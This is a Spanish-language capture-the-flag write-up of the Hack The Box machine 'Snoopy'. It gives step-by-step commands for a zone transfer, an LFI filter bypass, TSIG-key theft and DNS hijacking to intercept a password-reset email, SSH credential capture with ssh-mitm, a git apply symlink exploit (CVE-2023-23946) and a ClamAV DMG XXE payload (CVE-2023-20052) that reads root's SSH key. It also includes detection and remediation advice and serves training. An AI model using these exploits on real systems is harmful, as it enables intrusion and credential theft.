---
title: "HTB — Snoopy"
date: 2026-12-17 14:30:00 -0500
categories: [Writeups, HTB]
tags: [htb, linux, web, lfi, dns, axfr, nsupdate, tsig, mattermost, ssh-mitm, git, cve-2023-23946, clamav, cve-2023-20052, xxe, privesc]
logo: logo.png
image:
  path: banner.png
  alt: "Snoopy — Hack The Box"
description: "Una LFI filtra la clave TSIG de BIND; con ella creamos mail.snoopy.htb, interceptamos el correo de reseteo de Mattermost, capturamos credenciales SSH con ssh-mitm y terminamos con un git apply vía symlink (CVE-2023-23946) y un XXE en el parser DMG de ClamAV (CVE-2023-20052)."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Linux (Ubuntu 22.04) |
| Dificultad | Difícil |
| IP | `<IP_SNOOPY>` |
| Técnicas | Transferencia de zona (AXFR) · LFI con bypass de filtro `....//` · Robo de clave TSIG · `nsupdate` · Interceptar correo de reseteo con Postfix · Mattermost · ssh-mitm · `sudo git apply` + symlink (CVE-2023-23946) · XXE en ClamAV DMG (CVE-2023-20052) |

Snoopy es la web de una empresa de seguridad con un BIND que permite transferencias de zona y una descarga de archivos vulnerable a LFI. La LFI no da shell, pero sí algo mejor: la **clave TSIG** con la que BIND acepta actualizaciones dinámicas de la zona `snoopy.htb`. Con ella creamos `mail.snoopy.htb` apuntando a nuestra máquina, montamos un Postfix y pedimos un reseteo de contraseña en Mattermost para `sbrown`: el correo nos llega a nosotros.

Dentro de Mattermost, el canal general cuenta que `cbrown` entra por SSH a los servidores que se piden con el comando `/server_provision`. Le pedimos uno con nuestra IP, ponemos **ssh-mitm** delante y capturamos su contraseña. Desde ahí son dos `sudo` con dos CVE: `git apply` (2.34.1) sigue un symlink renombrado y nos deja escribir el `authorized_keys` de `sbrown`, y `clamscan --debug` (ClamAV 1.0.0) imprime el resultado de un **XXE** en un DMG, que nos da la clave SSH de root.

> [!note] Cadena de ataque
> AXFR → subdominios (`mm`, `provisions`…) → LFI en `/download?file=` (`....//`) → `named.conf` → clave TSIG `rndc-key` → `nsupdate`: `mail.snoopy.htb` → IP atacante → Postfix + reseteo de contraseña de `sbrown` en Mattermost → chat: `cbrown` hace SSH a los servidores que se aprovisionan → `/server_provision` + ssh-mitm → contraseña de `cbrown` → `sudo -u sbrown git apply` + symlink (CVE-2023-23946) → `authorized_keys` de `sbrown` (user) → `sudo clamscan --debug` + DMG con XXE (CVE-2023-20052) → `/root/.ssh/id_rsa` → root.

## Reconocimiento

```bash
sudo nmap -p- --min-rate 5000 -sS -Pn -n -oN all-ports.txt <IP_SNOOPY>
nmap -sCV -p22,53,80 -oN services.txt <IP_SNOOPY>
```

| Puerto | Servicio | Notas |
| --- | --- | --- |
| 22/tcp | SSH | OpenSSH (Ubuntu) |
| 53/tcp | DNS | ISC BIND 9.18.12 |
| 80/tcp | HTTP | nginx, web "SnoopySec" |

La web da un correo de contacto, `info@snoopy.htb`, así que añadimos `snoopy.htb` a `/etc/hosts`. Un DNS expuesto en TCP es la primera invitación a probar una transferencia de zona.

### Transferencia de zona

```bash
dig axfr snoopy.htb @<IP_SNOOPY>
```

```text
snoopy.htb.             86400 IN SOA   ns1.snoopy.htb. ns2.snoopy.htb. 2022032612 ...
snoopy.htb.             86400 IN NS    ns1.snoopy.htb.
snoopy.htb.             86400 IN NS    ns2.snoopy.htb.
mattermost.snoopy.htb.  86400 IN A     172.18.0.3
mm.snoopy.htb.          86400 IN A     127.0.0.1
ns1.snoopy.htb.         86400 IN A     10.0.50.10
ns2.snoopy.htb.         86400 IN A     10.0.51.10
postgres.snoopy.htb.    86400 IN A     172.18.0.2
provisions.snoopy.htb.  86400 IN A     172.18.0.4
www.snoopy.htb.         86400 IN A     127.0.0.1
```

Las IP `172.18.0.x` son contenedores de Docker internos, pero `mm.snoopy.htb` responde a través del nginx del host: es un **Mattermost**. Lo añadimos a `/etc/hosts` junto a los demás.

Dos detalles que importan después:

- No existe ningún `mail.snoopy.htb` (`dig` devuelve `NXDOMAIN`), aunque la web habla de correos.
- Mattermost tiene "¿Olvidaste tu contraseña?", que manda un enlace por correo.

## La LFI de `/download`

La web tiene un botón para descargar un "press package". La petición es `/download?file=announcement.pdf` y lo que devuelve es un **ZIP** con el archivo dentro de `press_package/`.

El parámetro `file` filtra `../`, pero lo hace una sola vez y sin recursividad, así que `....//` vuelve a quedar en `../` después de quitar la secuencia del medio:

```bash
curl -s 'http://snoopy.htb/download?file=....//....//....//....//etc/passwd' -o passwd.zip
unzip -o passwd.zip && grep 'sh$' press_package/etc/passwd | cut -d: -f1
```

```text
root
cbrown
sbrown
lpelt
cschultz
vgray
```

> [!tip] LFI que devuelve un ZIP
> No te quedes en "no me sale el texto en la respuesta". Guarda la salida en un archivo, mira qué es (`file`) y descomprímela. Un pequeño script que pida la ruta, descomprima y haga `cat` acelera mucho la enumeración.

Con lectura de archivos, lo interesante no son solo las claves SSH (no las había a nuestro alcance) sino la **configuración de los servicios**. En este caso, BIND:

```bash
# /etc/bind/named.conf
key "rndc-key" {
    algorithm hmac-sha256;
    secret "<TSIG_SECRET>";
};
```

```bash
# /etc/bind/named.conf.local
zone "snoopy.htb" IN {
    type master;
    file "/var/lib/bind/db.snoopy.htb";
    allow-update { key "rndc-key"; };
    ...
};
```

`allow-update { key "rndc-key"; }` significa que **quien tenga esa clave puede añadir o borrar registros** de la zona. Y la tenemos.

## Foothold (1): controlar el DNS para robar un correo

### Crear `mail.snoopy.htb`

Con `nsupdate` y la clave TSIG creamos el registro que faltaba apuntando a nuestra máquina:

```bash
cat > mail.txt <<'EOF'
server <IP_SNOOPY>
zone snoopy.htb
update add mail.snoopy.htb 86400 A <IP_ATACANTE>
send
EOF
nsupdate -y hmac-sha256:rndc-key:<TSIG_SECRET> mail.txt
dig +short mail.snoopy.htb @<IP_SNOOPY>
```

> [!warning] El registro desaparece
> La máquina tiene una tarea de limpieza que restaura la zona cada poco tiempo. Si el reseteo no llega, comprueba con `dig` que el registro sigue ahí y **vuelve a lanzar `nsupdate` justo antes** de pedir el correo.

### Un servidor de correo que reciba

Mattermost entregará el correo al registro `mail.snoopy.htb` (no hay MX, así que usa el registro A). Necesitamos algo escuchando en el 25/tcp que acepte correo para `@snoopy.htb`. Un `aiosmtpd` rápido no bastó (la conversación SMTP no terminaba bien), así que montamos un Postfix de verdad:

```bash
sudo apt install postfix        # "Internet Site", nombre de correo: snoopy.htb
sudo useradd sbrown
sudo touch /var/mail/sbrown && sudo chown sbrown:mail /var/mail/sbrown
sudo systemctl restart postfix
```

Postfix acepta correo para `snoopy.htb` porque está en `mydestination`, y lo entrega al buzón local del usuario `sbrown`.

### Reseteo de contraseña en Mattermost

En `http://mm.snoopy.htb` pedimos restablecer la contraseña de `sbrown@snoopy.htb` y leemos el buzón:

```bash
sudo cat /var/mail/sbrown
```

Llega un correo de `no-reply@snoopy.htb` con asunto `[Mattermost] Reset your password` y `Content-Transfer-Encoding: quoted-printable`: los `=` aparecen como `=3D` y las líneas largas se cortan con un `=` al final. El enlace sale partido así:

```text
http://mm.snoopy.htb/reset_password_complete?token=3D<TOKEN_PARTE_1>=
<TOKEN_PARTE_2>
```

Quitamos el `=` de fin de línea, unimos los trozos y cambiamos `=3D` por `=`. Con el enlace limpio ponemos una contraseña nueva (`<PASS_SBROWN_NUEVA>`) y entramos en Mattermost como `sbrown`.

> [!tip] Si controlas el DNS, controlas el correo
> Robar la clave TSIG (o cualquier credencial del DNS) no es "solo DNS": cualquier flujo que mande un secreto por correo a ese dominio (reseteos, enlaces mágicos, 2FA por email) pasa a ser tuyo.

## Foothold (2): Mattermost y ssh-mitm

### Leer el chat

En **Town Square** se habla de un servicio nuevo para pedir servidores: el comando `/server_provision` abre un formulario con correo, sistema operativo (`Linux - TCP/2222` o `Windows - TCP/5985`) e IP. Según el canal, `cbrown` es quien **entra por SSH al servidor** para dejarlo listo. Es decir: si le damos nuestra IP, `cbrown` intentará autenticarse por SSH contra nosotros en el puerto 2222.

### ssh-mitm

[ssh-mitm](https://github.com/ssh-mitm/ssh-mitm) hace de proxy SSH: acepta la conexión, registra las credenciales y la reenvía al servidor real. Lo instalamos en un entorno virtual (en el Kali chocaba con la versión de `protobuf` del sistema):

```bash
python3 -m venv ~/venvs/sshmitm && source ~/venvs/sshmitm/bin/activate
pip install ssh-mitm
ssh-mitm server --listen-port 2222 --remote-host <IP_SNOOPY>
```

Enviamos `/server_provision` con `Linux - TCP/2222` y `<IP_ATACANTE>`. Al poco:

```text
... client version: ssh-2.0-paramiko_3.1.0 (desde <IP_SNOOPY>)
Remote authentication succeeded
    Remote Address: <IP_SNOOPY>:22
    Username: cbrown
    Password: <PASS_CBROWN>
got remote command: ls -la
... session closed
```

El cliente es un script con **paramiko** que entra, ejecuta `ls -la` y se va. No necesitamos más: ya tenemos la contraseña.

```bash
ssh cbrown@<IP_SNOOPY>
```

## Escalada (1): `git apply` como sbrown (CVE-2023-23946)

```bash
cbrown@snoopy:~$ sudo -l
User cbrown may run the following commands on snoopy:
    (sbrown) PASSWD: /usr/bin/git ^apply -v [a-zA-Z0-9.]+$
cbrown@snoopy:~$ git --version
git version 2.34.1
```

Podemos aplicar parches como `sbrown`, con un nombre de archivo de solo letras, números y puntos. Git 2.34.1 es vulnerable a **CVE-2023-23946**: `git apply` comprueba que no se escriba a través de symlinks, pero esa comprobación falla si el **propio parche renombra** un symlink y luego crea un archivo "dentro" del nombre nuevo. El resultado es escritura fuera del árbol de trabajo, como el usuario que ejecuta git.

Preparamos un directorio en el que `sbrown` pueda escribir, un symlink a su `.ssh` y una clave nuestra:

```bash
mkdir /tmp/x && chmod 777 /tmp/x && cd /tmp/x
ln -s /home/sbrown/.ssh symlink
ssh-keygen -t ed25519 -f k -N ''
```

El parche renombra `symlink` a `renamed-symlink` y crea `renamed-symlink/authorized_keys`:

```diff
diff --git a/symlink b/renamed-symlink
similarity index 100%
rename from symlink
rename to renamed-symlink
--
diff --git /dev/null b/renamed-symlink/authorized_keys
new file mode 100644
index 0000000..039727e
--- /dev/null
+++ b/renamed-symlink/authorized_keys
@@ -0,0 +1,1 @@
+<CLAVE_PUBLICA>
```

(`<CLAVE_PUBLICA>` es el contenido de `k.pub`.)

```bash
sudo -u sbrown /usr/bin/git apply -v p.patch
```

```text
Applied patch symlink => renamed-symlink cleanly.
Applied patch renamed-symlink/authorized_keys cleanly.
```

```bash
ssh -i k sbrown@localhost
```

La flag de usuario está en el home de `sbrown`.

> [!tip] `sudo` sobre una herramienta "inofensiva"
> Antes de buscar en GTFOBins, mira la **versión** de lo que te dejan ejecutar. `git apply` no tiene entrada de GTFOBins, pero una versión vieja con un CVE de escritura arbitraria es igual de buena.

## Escalada (2): ClamAV y un DMG con XXE (CVE-2023-20052)

```bash
sbrown@snoopy:~$ sudo -l
User sbrown may run the following commands on snoopy:
    (root) NOPASSWD: /usr/local/bin/clamscan ^--debug /home/sbrown/scanfiles/[a-zA-Z0-9.]+$
sbrown@snoopy:~$ clamscan --version
ClamAV 1.0.0/26853/...
```

ClamAV 1.0.0 tiene **CVE-2023-20052**: el parser de imágenes DMG de macOS lee el *plist* XML del final del archivo con las entidades externas activadas. Un DMG con un `<!ENTITY xxe SYSTEM "/root/.ssh/id_rsa">` hace que `clamscan`, que corre como root, lea ese archivo. Y con `--debug` el contenido del plist acaba impreso en la salida.

### Construir el DMG

Usamos el repo [nokn0wthing/CVE-2023-20052](https://github.com/nokn0wthing/CVE-2023-20052), que trae un Dockerfile con `genisoimage`, `dmg` (libdmg-hfsplus) y `bbe`. El Dockerfile usa una imagen Debian vieja cuyos repositorios ya no existen, así que hubo que arreglarlo: apuntar a `archive.debian.org` (stretch) con `[trusted=yes]` y quitar el `apt-key`.

```bash
docker build -t cve-2023-20052 .
docker run -v $(pwd):/exploit -it cve-2023-20052 bash
# dentro del contenedor
genisoimage -D -V "exploit" -no-pad -r -apple -file-mode 0777 -o test.img . && dmg dmg test.img test.dmg
```

Ahora hay que cambiar el `DOCTYPE` del plist por uno con la entidad, y meter `&xxe;` en un sitio que ClamAV imprima (la clave `blkx`). **Ojo:** la cadena que da el README no coincidía con la de nuestro DMG, así que `bbe` no cambiaba nada. Hay que mirar la real antes:

```bash
strings test.dmg | grep DOCTYPE
# <!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">

bbe -e 's|<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">|<!DOCTYPE plist [<!ENTITY xxe SYSTEM "/root/.ssh/id_rsa"> ]>|' \
    -e 's/blkx/&xxe\;/' test.dmg -o exploit.dmg

strings exploit.dmg | grep -E 'ENTITY|xxe'
```

> [!warning] Comprueba el payload
> Si `strings exploit.dmg` no enseña la entidad y el `&xxe;`, el reemplazo no ha ocurrido y `clamscan` no va a filtrar nada. Esa comprobación ahorra mucho tiempo.

### Lanzar el escaneo

`sbrown` no tiene contraseña para `scp`, pero `cbrown` sí: subimos el DMG como `cbrown` a `/tmp/x` (que es 777) y desde `sbrown` lo copiamos a `scanfiles`:

```bash
scp exploit.dmg cbrown@<IP_SNOOPY>:/tmp/x/
# como sbrown
cp /tmp/x/exploit.dmg ~/scanfiles/
sudo /usr/local/bin/clamscan --debug /home/sbrown/scanfiles/exploit.dmg 2>&1 | grep -A40 BEGIN
```

```text
LibClamAV debug: cli_scandmg: wanted blkx, text value is -----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
...
-----END OPENSSH PRIVATE KEY-----
```

Limpiamos los prefijos `LibClamAV debug:` si los hay, guardamos la clave y entramos:

```bash
chmod 600 root_rsa
ssh -i root_rsa root@<IP_SNOOPY>
```

```text
root@snoopy:~# id
uid=0(root) gid=0(root) groups=0(root)
```

## Limpieza

- DNS: borrar el registro que creamos (`update delete mail.snoopy.htb A` con `nsupdate`), aunque la tarea de limpieza de la máquina también lo restaura.
- Mattermost: la contraseña de `sbrown` quedó cambiada a `<PASS_SBROWN_NUEVA>`.
- Quitar nuestra clave de `/home/sbrown/.ssh/authorized_keys`.
- Borrar `/tmp/x` y `/home/sbrown/scanfiles/exploit.dmg`.
- En la máquina atacante: parar Postfix, borrar el usuario `sbrown` y su buzón, y cerrar ssh-mitm.

## Lecciones aprendidas

- **DNS con TCP abierto → prueba AXFR.** Dio todos los subdominios, incluido el Mattermost.
- **Filtros de `../` no recursivos se saltan con `....//`.**
- **Con una LFI, lee la configuración de los servicios**, no solo `id_rsa`. `named.conf` tenía la clave para modificar la zona.
- **Clave TSIG + `allow-update` = control del DNS = control del correo** de ese dominio, y con él cualquier reseteo de contraseña.
- **Montar un MTA real** (Postfix) cuando uno "rápido" no funciona, y saber decodificar quoted-printable.
- **Leer los chats internos.** Town Square explicaba quién hacía SSH a qué y cómo provocarlo.
- **Si alguien se conecta a ti por SSH, ssh-mitm** captura sus credenciales.
- **`sudo` sobre binarios legítimos: mira la versión.** `git apply` (CVE-2023-23946) y `clamscan` (CVE-2023-20052) eran las dos escaladas.
- **Verifica el payload antes de lanzarlo** (`strings`): el README del exploit no coincidía con el DMG real.

## Cadena de ataque

```text
nmap → 22 (SSH), 53 (BIND 9.18.12), 80 (nginx, SnoopySec)
  → dig axfr snoopy.htb → mm, mattermost, postgres, provisions, www, ns1/ns2
  → /download?file=....//....//etc/passwd (ZIP) → usuarios
  → /etc/bind/named.conf → rndc-key (hmac-sha256) ; named.conf.local → allow-update { key rndc-key }
  → nsupdate -y hmac-sha256:rndc-key:<TSIG_SECRET> → mail.snoopy.htb A <IP_ATACANTE>
  → Postfix local + usuario sbrown → reseteo en mm.snoopy.htb → token (quoted-printable)
  → <PASS_SBROWN_NUEVA> → Mattermost como sbrown
  → Town Square: cbrown hace SSH a los servidores de /server_provision
  → ssh-mitm --listen-port 2222 + /server_provision (Linux - TCP/2222, <IP_ATACANTE>)
  → <PASS_CBROWN> → SSH como cbrown
  → sudo -u sbrown git apply -v p.patch (git 2.34.1, CVE-2023-23946, symlink renombrado)
  → /home/sbrown/.ssh/authorized_keys → SSH como sbrown (user)
  → sudo clamscan --debug scanfiles/exploit.dmg (ClamAV 1.0.0, CVE-2023-20052, XXE)
  → /root/.ssh/id_rsa → SSH como root
```

## Visión defensiva

- **Detección:** peticiones `AXFR` desde IPs externas (logs de BIND, categoría `xfer-out`); actualizaciones dinámicas de la zona (`update` en los logs de BIND) desde IPs que no son las de administración; peticiones web con `....//` o `../` codificado en parámetros de archivo; reseteos de contraseña en Mattermost seguidos de inicio de sesión desde una IP nueva; conexiones SSH salientes desde los equipos de administración a IPs fuera del inventario; ejecuciones de `git apply` y `clamscan` vía `sudo` (auditd o los logs de `sudo`) y escrituras en `authorized_keys`.
- **Mitigación:** limitar `allow-transfer` a los secundarios reales; no dejar la clave TSIG en un archivo que lea el proceso web, y restringir `allow-update` también por IP; validar los nombres de archivo con una lista blanca en lugar de filtrar `../`; en el aprovisionamiento automático, usar claves SSH y verificar la huella del host (`StrictHostKeyChecking`) en vez de contraseña; actualizar git y ClamAV; no dar `sudo` sobre herramientas que procesan contenido controlado por el usuario.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| Transferencia de zona (AXFR) abierta | Medio | Restringir `allow-transfer` a los servidores secundarios autorizados |
| LFI en `/download?file=` con filtro evitable | Alto | Servir solo archivos de una lista blanca por identificador; normalizar la ruta y comprobar que queda dentro del directorio permitido |
| Clave TSIG legible y con permiso de actualización de la zona | Crítico | Rotar la clave, guardarla con permisos solo para `bind`, y combinar `allow-update` con restricción por IP (o usar `update-policy`) |
| El reseteo de contraseña depende solo del correo, sin otro factor | Alto | MFA en Mattermost y avisos al usuario cuando se pide un reseteo |
| Aprovisionamiento que hace SSH con contraseña a IPs indicadas por usuarios | Alto | Autenticación por clave, verificación de huella del host y validación de las IP solicitadas |
| `sudo git apply` con git 2.34.1 (CVE-2023-23946) | Alto | Actualizar git y eliminar la regla de `sudo` |
| `sudo clamscan --debug` con ClamAV 1.0.0 (CVE-2023-20052) | Crítico | Actualizar ClamAV (1.0.1 o superior) y no permitir `--debug` como root sobre archivos de usuarios |

## Referencias

- [Snoopy — Hack The Box](https://app.hackthebox.com/machines/Snoopy)
- [nsupdate — BIND 9](https://bind9.readthedocs.io/en/latest/manpages.html#nsupdate-dynamic-dns-update-utility)
- [ssh-mitm](https://github.com/ssh-mitm/ssh-mitm)
- [CVE-2023-23946 — git](https://github.com/git/git/security/advisories/GHSA-r87m-v37r-cwfh)
- [CVE-2023-20052 — PoC de nokn0wthing](https://github.com/nokn0wthing/CVE-2023-20052)
